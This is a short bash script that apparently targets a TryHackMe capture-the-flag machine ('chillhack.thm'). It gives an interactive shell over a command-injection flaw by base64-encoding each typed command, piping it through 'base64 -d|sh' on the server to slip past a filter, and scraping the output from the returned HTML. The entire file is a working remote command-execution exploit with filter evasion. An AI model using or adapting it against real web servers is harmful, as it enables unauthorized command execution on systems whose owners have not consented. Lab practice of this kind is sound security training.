#!/usr/bin/env bash

_url="http://chillhack.thm/secret/"

redC=$'\e[1;31m'
greenC=$'\e[1;32m'
yellowC=$'\e[1;33m'
cyanC=$'\e[36m'
resetC=$'\e[0m'


sig_handler() {
    echo -e "\n ${yellowC}[i]${resetC} Saliendo..."
    exit
}

trap sig_handler SIGINT


echo
while true;
do

    cmd=""
    read -r -p "${greenC} >> ${resetC}" cmd

    codified=$(echo "$cmd" | base64)

    req=$(curl -s "$_url" -X POST --data-urlencode "command=echo '$codified'|base64 -d|sh 2>&1")

    startLine=$(echo "$req" | grep -n "</form" | cut -d':' -f1)
    endLine=$(echo "$req" | grep -n "</h2>" | cut -d':' -f1)

    echo "$req" | awk '/<h2/,/<\/h2>/' | sed -e '1s/<h2[^>]*>//' -e '$s/<\/h2>//' | sed '/^[[:space:]]*$/d'
    #echo "$req"
    echo

done



